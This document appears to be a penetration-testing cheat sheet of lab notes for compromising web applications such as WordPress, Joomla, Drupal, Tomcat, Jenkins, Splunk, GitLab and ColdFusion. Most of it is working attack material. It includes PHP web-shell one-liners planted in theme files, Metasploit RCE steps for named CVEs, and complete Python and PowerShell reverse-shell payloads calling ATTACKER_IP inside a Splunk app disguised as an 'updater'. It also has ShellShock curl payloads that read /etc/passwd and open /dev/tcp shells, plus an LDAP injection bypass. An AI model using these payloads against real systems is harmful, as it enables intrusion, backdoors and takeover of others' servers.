### Wordpress

#### Version Fingerprinting
```bash
wpscan --url http://TARGET/ --enumerate u,ap,at #finds version, users, themes, and plugins
```
#### Code Execution
```
1. log in to /wp-admin
2. Appearance -> Theme Editor
3. select a theme -> edit an unused file (e.g. 404.php)
4. add PHP one-liner: system($_GET['cmd']);
5. save -> access at /wp-content/themes/<theme>/404.php?cmd=id
```
### Joomla
#### Version Fingerprinting
```bash
joomscan -u http://<TARGET_IP> #finds version, users, and themes
```
#### Code Execution
```
1. log in to /administrator
2. Extensions -> Templates -> Templates
3. select template (e.g. protostar) -> edit error.php
4. add: system($_GET['dcfdd5e021a869fcc6dfaef8bf31377e']);
5. curl http://TARGET/templates/protostar/error.php?dcfdd5e021a869fcc6dfaef8bf31377e=id
```
### Drupal
#### Version Fingerprinting
```bash
droopescan scan drupal -u http://TARGET/ #finds version, users, and themes
```
#### Code Execution
Use Metasploit for RCE with Drupalgeddon CVEs:

| CVE                            | Versions       | Auth | Attack Chain            |
| ------------------------------ | -------------- | ---- | ----------------------- |
| CVE-2014-3704 (Drupalgeddon 1) | 7.0-7.31       | No   | SQLi --> admin creation |
| CVE-2018-7600 (Drupalgeddon 2) | <7.58 / <8.5.1 | No   | Direct RCE              |
| CVE-2018-7602 (Drupalgeddon 3) | 7.x / 8.x      | Yes  | RCE via Form API        |
#### Drupalgaddeon 1 Steps
1. msfconsole
2. search exploit/multi/http/drupal_drupageddon
3. use 0
4. show options
5. set RHOST TARGET_IP
6. set RPORT TARGET_PORT
7. set LHOST LOCAL_IP
8. set LPORT LOCAL_PORT
9. run
#### Drupalgaddeon 2 Steps
1. msfconsole
2. search exploit/unix/webapp/drupal_drupalgeddon2
3. use 0
4. show options
5. set RHOST TARGET_IP
6. set RPORT TARGET_PORT
7. set LHOST LOCAL_IP
8. set LPORT LOCAL_PORT
9. run
#### Drupalgaddeon 3 Steps
1. msfconsole
2. search exploit/multi/http/drupal_drupageddon3
3. use 0
4. show options
5. set RHOST TARGET_IP
6. set RPORT TARGET_PORT
7. set LHOST LOCAL_IP
8. set LPORT LOCAL_PORT
9. run
### Apache Tomcat
#### Version Fingerprinting
```bash
curl -i http://TARGET #Version should be in headers
```
#### Code Execution
##### WAR File Method (Requires Auth):
1. msfconsole
2. search exploit/multi/http/tomcat_mgr_upload
3. use 0
4. show options
5. set RHOST TARGET_IP
6. set RPORT TARGET_PORT
7. set LHOST LOCAL_IP
8. set LPORT LOCAL_PORT
9. exploit
##### Ghostcat (CVE-2020-1938) Method (No Auth):
Affects version: 9.0.0M1-9.0.30, 8.5.0-8.5.50, 7.0.0-7.0.99, 6.x
1. msfconsole
2. search auxiliary/admin/http/tomcat_ghostcat
3. use 0
4. show options
5. set RHOST TARGET_IP
6. set RPORT TARGET_PORT
7. set LHOST LOCAL_IP
8. set LPORT LOCAL_PORT
9. run
##### Tomcat CGI (CVE-2019-0232) Method (No Auth):
Affects version: 9.0.0M1-9.0.17, 8.5.0-8.5.39, 7.0.0-7.0.93
1. msfconsole
2. search exploit/windows/http/tomcat_cgi_cmdlineargs
3. use 0
4. show options
5. set RHOST TARGET_IP
6. set RPORT TARGET_PORT
7. set LHOST LOCAL_IP
8. set LPORT LOCAL_PORT
9. run
### Jenkins
#### Version Fingerprinting
```bash
curl -i http://TARGET #Version should be in headers
```
#### Code Execution
##### Jenkins Script Console RCE
1. msfconsole
2. search exploit/multi/http/jenkins_script_console
3. use 0
4. show options
5. set RHOST TARGET_IP
6. set RPORT TARGET_PORT
7. set LHOST LOCAL_IP
8. set LPORT LOCAL_PORT
9. set USERNAME (username)
10. set PASSWORD (password)
11. exploit
### Splunk
#### Version Fingerprinting
```bash
curl -k https://TARGET/services | grep "build" #Version should be in response
```
#### Code Execution
##### RCE with Custom App
1. Install the web shell
```bash
wget https://github.com/0xjpuff/reverse_shell_splunk/archive/refs/heads/master.zip
unzip master.zip
cd ./reverse_shell_splunk-master/reverse_shell_splunk
```
2. Edit the `inputs.conf` file according to the target OS
```bash
cd default
nano inputs.conf

#Within nano
[script://./bin/rev.py]
disabled = 0 # <-- set to 1 to disable if Windows
interval = 10
sourcetype = pentest

[script://./bin/rev.bat]
disabled = 0 # <-- set to 1 to disable if Linux
interval = 10
sourcetype = pentest
```
3. Edit the `rev.py` or `run.ps1` depending on if the target OS is Linux or Windows respectively
```bash
#Within nano (rev.py)
import sys,socket,os,pty

ip="ATTACKER_IP"
port="PORT"
s=socket.socket()
s.connect((ip,int(port)))
[os.dup2(s.fileno(),fd) for fd in (0,1,2)]
pty.spawn('/bin/bash')

#Within nano (rev.ps1)
$client = New-Object System.Net.Sockets.TCPClient('ATTACKER_IP',ATTACKER_PORT);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2  = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()
```
4. Compress the shell as a tarball
```bash
tar -cvzf updater.tgz ./reverse_shell_splunk
mv updater.tgz reverse_shell_splunk.spl #rename to accepted splunk app file
```
5. Start a netcat listener on any available port
```bash
nc -lvnp PORT
```
6. Upload the `reverse_shell_splunk.spl` file at the endpoint `http://TARGET/en-US/manager/search/apps/local`
7. Click `Install app from file` to upload
8. Click `Save` if needed to save the app and then try accessing it, you should get a session on your netcat listener
### PRTG Network Monitor
#### Version Fingerprinting
```bash
curl -i http://TARGET/index.htm #Version should be in headers
```
#### Code Execution
##### Auth RCE with CVE-2018-9276 (Metasploit)
1. msfconsole
2. search exploit/windows/http/prtg_authenticated_rce
3. use 0
4. show options
5. set RHOST TARGET_IP
6. set RPORT TARGET_PORT
7. set LHOST LOCAL_IP
8. set LPORT LOCAL_PORT
9. set ADMIN_USERNAME  (username)
10. set ADMIN_PASSWORD (password)
11. set PAYLOAD windows/meterpreter/reverse_tcp
12. check
13. run
### osTicket
#### Escalating to Gitlab
```
1. find GitLab/Slack requiring company email to register
2. submit ticket to osTicket -> get temp email: 940288@inlanefreight.local
3. register on GitLab with the temp email
4. confirmation email appears in osTicket ticket
5. click confirmation link -> access GitLab
```
### Gitlab
#### Version Fingerprinting
```bash
curl --header "PRIVATE-TOKEN: <YOUR_TOKEN>" http://TARGET/api/v4/version #Version should be in response, requires auth
```
#### Code Execution
##### CVE-2021-22205 Method (Requires Auth)
1. msfconsole
2. search exploit/multi/http/gitlab_exif_rce
3. user 0
4.  show options
5. set RHOST TARGET_IP
6. set RPORT TARGET_PORT
7. set LHOST LOCAL_IP
8. set LPORT LOCAL_PORT
9. run
### ShellShock CGI
#### Fuzzing CGI Apps
```bash
ffuf -u http://TARGET/cgi-bin/FUZZ -w /usr/share/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-small.txt -e cgi
```
#### Code Execution
##### User-Agent RCE Method:
1. Identify the `*.cgi` file that is accessible
2. Test a basic RCE command to verify
```bash
curl -H 'User-Agent: () { :; }; echo ; echo ; /bin/cat /etc/passwd' bash -s :'' http://TARGET/cgi-bin/FILENAME.cgi
```
3. Start a netcat listener on any available port
```bash
nc -lvnp PORT
```
4. Upload the web shell and establish a foothold
```bash
curl -H 'User-Agent: () { :; }; /bin/bash -i >& /dev/tcp/LOCAL_IP/PORT 0>&1' http://TARGET/cgi-bin/FILENAME.cgi
```
### ColdFusion
#### Version Fingerprinting
```bash
curl -s https://TARGET/CFIDE/administrator/ | grep -i "version" #Version should be in response
```
#### Code Execution
##### CVE-2009-2265 Method (Metasploit)
1. msfconsole
2. search exploit/windows/http/coldfusion_fckeditor
3. user 0
4. show options
5. set RHOST TARGET_IP
6. set RPORT TARGET_PORT
7. set LHOST LOCAL_IP
8. set LPORT LOCAL_PORT
9. set PAYLOAD java/jsp_shell_reverse_tcp
10. run
### IIS Tilde Enumeration
#### Version Fingerprinting
```bash
nmap -p- -A -T4 TARGET_IP #IIS version should be in output
```
#### Tilde Enumeration (versions 5.0-8.5)
1. Run a shortscan (https://github.com/bitquark/shortscan) check to confirm vulnerability
```bash
shortscan --isvuln http://TARGET
```
2. If confirmed start a basic enumeration task to find exposed files
```bash
shortscan --stabilise http://TARGET
```
### LDAP Attacks
#### Version Fingerprinting
```bash
nmap -p- -A -T4 TARGET_IP #LDAP version should be in output
```
#### Auth Bypass via Injection
```bash
ldapsearch -x -H ldap://TARGET -D "*" -w "*" -b "cn=admin,dc=example,dc=com"
```
### DLL Reverse Engineering for Hardcoded Credentials
1. Start GNU Debugger (gdb)
```bash
gdb ./program
```
2. Set CPU architecture and disassemble the main function
```bash
set disassembly-flavor intel
disas main
```
3. Look for database or external service connection initiations in the disassembly
4. Set a breakpoint at the suspicious memory address
```bash
b *INSERT_MEMORY_ADDRESS
```
5. Run the program so it stops on your breakpoint
```bash
run
#You should see the hardcoded credentials
```
##### Note
You can see the full source code of DLLs using dnSpy if installed on the windows host
